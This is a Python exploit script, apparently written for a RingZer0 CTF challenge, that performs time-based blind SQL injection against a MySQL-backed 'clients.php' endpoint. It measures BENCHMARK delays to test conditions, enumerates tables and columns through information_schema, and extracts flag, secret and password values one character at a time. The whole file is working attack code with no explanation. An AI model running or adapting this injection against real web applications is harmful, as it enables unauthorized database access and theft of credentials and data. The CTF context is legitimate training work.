#!/usr/bin/env python3
import re
import string
import time
from urllib.parse import quote

import requests


BASE = "http://challenges.ringzer0ctf.com:10189/clients.php?max="
PREFIX = "1,1 PROCEDURE analyse((select extractvalue(rand(),concat(0x3a,(IF("
SUFFIX = ",BENCHMARK(5000000,SHA1(1)),1))))),1)"


class Oracle:
    def __init__(self):
        self.s = requests.Session()
        self.s.headers["User-Agent"] = "codex-ctf-targeted-blind"
        self.threshold = 1.45

    def once(self, cond):
        url = BASE + quote(PREFIX + cond + SUFFIX, safe="")
        start = time.time()
        try:
            r = self.s.get(url, timeout=20)
            elapsed = time.time() - start
            return elapsed, r.status_code
        except requests.RequestException as exc:
            print(f"[!] request error for {cond}: {exc}")
            time.sleep(2)
            return None, None

    def check(self, cond, verify=True):
        elapsed, status = self.once(cond)
        if elapsed is None:
            elapsed, status = self.once(cond)
        if elapsed is None:
            return False
        first = elapsed > self.threshold
        if first and verify:
            elapsed2, _ = self.once(cond)
            second = elapsed2 is not None and elapsed2 > self.threshold
            print(f"[?] {cond} -> {elapsed:.2f}s, {elapsed2 if elapsed2 is not None else None}s => {first and second}")
            return first and second
        print(f"[{'T' if first else 'F'}] {cond} -> {elapsed:.2f}s")
        return first


def hx(s):
    return "0x" + s.encode().hex()


def exists_table(o, name):
    return o.check(f"(SELECT COUNT(*) FROM information_schema.tables WHERE table_schema=database() AND table_name={hx(name)})>0")


def exists_column(o, table, col):
    return o.check(
        f"(SELECT COUNT(*) FROM information_schema.columns WHERE table_schema=database() AND table_name={hx(table)} AND column_name={hx(col)})>0"
    )


def extract(o, expr, max_len=96):
    alphabet = "FLAG-" + string.ascii_letters + string.digits + "{}_@$.:/,- "
    out = ""
    for pos in range(1, max_len + 1):
        if o.check(f"LENGTH(({expr}))<{pos}", verify=True):
            return out
        found = False
        for ch in alphabet:
            if ch in alphabet[:alphabet.index(ch)]:
                continue
            if o.check(f"ASCII(SUBSTR(({expr}),{pos},1))={ord(ch)}", verify=True):
                out += ch
                print(f"[+] char {pos}: {ch!r} -> {out!r}")
                found = True
                break
        if not found:
            for code in range(32, 127):
                if o.check(f"ASCII(SUBSTR(({expr}),{pos},1))={code}", verify=True):
                    out += chr(code)
                    print(f"[+] char {pos}: {chr(code)!r} -> {out!r}")
                    found = True
                    break
        if not found:
            raise RuntimeError(f"no char at pos {pos}; so far {out!r}")
    return out


def main():
    o = Oracle()
    # sanity
    print("true?", o.check("1=1"))
    print("false?", o.check("1=2"))

    candidate_tables = [
        "flag",
        "flags",
        "secret",
        "secrets",
        "key",
        "keys",
        "client",
        "clients",
        "users",
        "admin",
        "0day",
        "zeroday",
    ]
    existing = []
    for table in candidate_tables:
        if exists_table(o, table):
            existing.append(table)
            print(f"[+] table exists: {table}")
    print(f"[+] existing candidates: {existing}")

    if not existing:
        expr = "SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database()"
        names = extract(o, expr, 128)
        print(f"[+] table_names={names}")
        existing = [n for n in names.split(",") if n]

    column_candidates = ["flag", "key", "secret", "value", "password", "pass", "name", "phone", "id"]
    for table in existing:
        cols = []
        for col in column_candidates:
            if exists_column(o, table, col):
                cols.append(col)
                print(f"[+] column exists: {table}.{col}")
        if not cols:
            expr = f"SELECT GROUP_CONCAT(column_name) FROM information_schema.columns WHERE table_schema=database() AND table_name={hx(table)}"
            names = extract(o, expr, 128)
            print(f"[+] columns {table}: {names}")
            cols = [n for n in names.split(",") if n]
        row_count = None
        for col in cols:
            if re.search(r"flag|key|secret|value|pass|name", col, re.I):
                for idx in range(0, 10):
                    expr = f"SELECT `{col}` FROM `{table}` LIMIT {idx},1"
                    val = extract(o, expr, 96)
                    print(f"[+] VALUE {table}.{col}[{idx}]={val}")
                    if "FLAG-" in val:
                        return


if __name__ == "__main__":
    main()
